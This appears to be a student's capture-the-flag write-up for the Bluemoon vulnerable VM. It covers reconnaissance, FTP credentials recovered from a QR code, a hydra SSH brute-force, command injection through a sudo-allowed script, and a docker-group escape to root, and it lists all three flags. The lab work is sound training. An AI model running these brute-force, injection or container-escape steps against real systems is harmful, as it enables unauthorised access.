# Vulnerability Analysis (Bluemoon)

**Name:** Ainsya Batrisya Binti Abdullah
**Matric No:** 52215125921

---

## 1. Setup

- Download the `bluemoon.ova` in UTM VirtualBox.
- Run Kali Linux and Bluemoon at the same time, under the same network.

---

## 2. Find Our Own IP Address

```bash
ifconfig
```

Output shows Kali's interface:

```
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.20.10.15  netmask 255.255.255.240  broadcast 172.20.10.15
```

---

## 3. Scan the Network for Bluemoon

```bash
nmap -sn 172.20.10.0/24
```

This scans the subnet to discover other live hosts, including the Bluemoon target machine.

---

## 4. Browse to Bluemoon's IP

Open a browser and navigate to the discovered IP address (`http://172.20.10.6`).

The landing page displays:

```
-- Welcome --
Are You Ready To Play With Me .....!
```

(Page title: *THE GAME BEGINS*)

---

## 5. Directory Enumeration

```bash
gobuster dir -u http://172.20.10.6 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Result:**

```
/server-status   (Status: 403) [Size: 276]
/hidden_text     (Status: 200) [Size: 1169]
```

Navigating to `/hidden_text` shows a "Maintenance" page, but a QR code image (`QR_C0d3.png`) is found within the directory.

---

## 6. Decode the QR Code

Upload the QR code image to [https://zxing.org/w/decode.jspx](https://zxing.org/w/decode.jspx) to extract the embedded script.

**Decoded raw text:**

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

This reveals FTP credentials:
- **Username:** `userftp`
- **Password:** `ftp@ssword`

---

## 7. Login via FTP

```bash
ftp 172.20.10.6
```

Logged in successfully using the credentials obtained from the QR code.

---

## 8. List and Download Files

```bash
ls
```

**Files found:**
```
information.txt
p_lists.txt
```

Both files are downloaded via FTP (`get information.txt`, `get p_lists.txt`).

---

## 9. View File Contents

```bash
cat information.txt
cat p_lists.txt
```

**information.txt:**
```
Hello robin ...!

I'm Already Told You About Your Password Weakness.
I will give a Password list. You May Choose Anyone of The Password.
```

**p_lists.txt** — a wordlist of candidate passwords for user `robin`.

---

## 10. Brute-Force SSH Credentials

```bash
hydra -l robin -P p_lists.txt ssh://172.20.10.6
```

**Result:**
```
[22][ssh] host: 172.20.10.6   login: robin   password: k4rv3ndh4nh4ck3r
1 of 1 target successfully completed, 1 valid password found
```

✅ **Password for `robin`:** `k4rv3ndh4nh4ck3r`

---

## 11. SSH Login as Robin

```bash
ssh robin@172.20.10.6
```

List files and read the first flag:

```bash
ls -al
cat user1.txt
```

**🚩 User-1 Flag:**
```
Flag{uSer1r34ch3d5ucc355fully}
```

---

## 12. Check Sudo Privileges

```bash
sudo -l
```

**Result:**
```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

Inspecting the script:

```bash
cat feedback.sh
```

```bash
#!/bin/bash
clear
echo -e "Script For FeedBack\n"
read -p "Enter Your Name : " name
echo ""
read -p "Enter You FeedBack About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null
echo -e "\nThanks For Your FeedBack ... !\n"
```

Note the script executes `$feedback` as a command — a command injection vulnerability.

---

## 13. Privilege Escalation to User Jerry

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

- **Name:** `Jerry`
- **Feedback:** `/bin/bash` (exploits the command injection to spawn a shell as `jerry`)

Read the second flag:

```bash
cd /home/jerry
cat user2.txt
```

**🚩 User-2 Flag:**
```
Flag{Y0ur34ch3du53r25uc355fully}
```

Message found:
```
You Are Reached Near To Me ... Try To Find
- Root
```

---

## 14. Upgrade to an Interactive Shell

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

Check group membership:

```bash
id
```

```
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Jerry is part of the **docker** group — a privilege escalation vector.

---

## 15. Exploit Docker Group for Root Access

```bash
docker image ls
```

```
REPOSITORY   TAG      IMAGE ID       CREATED      SIZE
alpine       latest   28f6e2705743   5 years ago  5.61MB
```

Mount the host filesystem into a privileged container:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Confirm root access:

```bash
id
```

```
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
```

Read the final flag:

```bash
cd /root
cat root.txt
```

**🚩 Root Flag:**
```
Congratulations

You Reached Root ... !

Flag{r00t-H4ckTh3P14n3t0nc34g41n}

Created By
    Kirthik - Karvendhan
    instagram = ____kirthik____

!......Bye See You Again......!
```

---

## Summary

| Stage | Technique | Result |
|---|---|---|
| Recon | `nmap`, `gobuster` | Found hidden directory + QR code |
| Initial Access | QR decode → FTP creds | Retrieved password list |
| Credential Access | `hydra` SSH brute-force | Cracked `robin`'s password |
| User-1 Flag | SSH login | `Flag{uSer1r34ch3d5ucc355fully}` |
| Privilege Escalation 1 | `sudo` script command injection | Shell as `jerry` |
| User-2 Flag | File read | `Flag{Y0ur34ch3du53r25uc355fully}` |
| Privilege Escalation 2 | Docker group → container mount | Root shell |
| Root Flag | File read | `Flag{r00t-H4ckTh3P14n3t0nc34g41n}` |
